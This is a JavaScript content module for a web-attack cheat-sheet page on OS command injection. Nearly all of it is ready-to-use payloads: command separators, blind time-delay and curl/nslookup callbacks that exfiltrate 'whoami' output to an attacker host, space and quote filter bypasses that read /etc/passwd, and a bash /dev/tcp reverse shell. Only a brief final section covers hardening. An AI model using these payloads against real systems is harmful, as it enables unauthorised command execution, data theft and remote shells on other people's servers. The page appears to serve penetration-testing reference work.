import { h2, h3, p, cmd, code, note } from '../../lib.mjs';

export default {
  slug: 'web_attack/os_command_injection',
  title: 'OS Command Injection',
  eyebrow: 'input ; id',
  lead: 'When the app passes your input to a shell, chain your own commands onto the intended one.',
  body: [
    h2('Separators'),
    p('Where the app builds a shell command from input (ping tools, converters, filename handlers), inject a separator plus your command.'),
    code(';  |  ||  &  &&  `cmd`  $(cmd)  %0a (newline)', 'payload'),
    code('127.0.0.1; id\n127.0.0.1 | id\n127.0.0.1 && id\n127.0.0.1 %0a id', 'payload'),

    h2('Blind detection'),
    p('No output returned? Confirm execution out-of-band.'),
    h3('Time delay'),
    code('127.0.0.1; sleep 5\n127.0.0.1 & ping -c 5 127.0.0.1 &', 'payload'),
    h3('DNS / HTTP callback'),
    cmd('python3 -m http.server $local_port', { note: 'then watch for the hit' }),
    code('127.0.0.1; curl http://$local_ip:$local_port/$(whoami)', 'payload'),
    note('For DNS exfil use an interactsh/Burp Collaborator host: `; nslookup $(whoami).<your-oob-domain>`.'),

    h2('Filter / space bypass'),
    code('No spaces:   cat</etc/passwd        {cat,/etc/passwd}       cat$IFS/etc/passwd\nQuotes:      w\'h\'o\'a\'m\'i            c"a"t /etc/passwd\nEncoded NL:  %0a / %0d', 'payload'),

    h2('To a shell'),
    p('Once execution is confirmed, go interactive — see [Shells](../shell).'),
    code('; bash -c "bash -i >& /dev/tcp/$local_ip/$local_port 0>&1"', 'payload'),

    h2('Hardening (blue side)'),
    p('Avoid shelling out entirely; use language-native APIs. If you must, pass arguments as an array (no shell), and allow-list values. Never interpolate user input into a shell string.'),
  ],
};
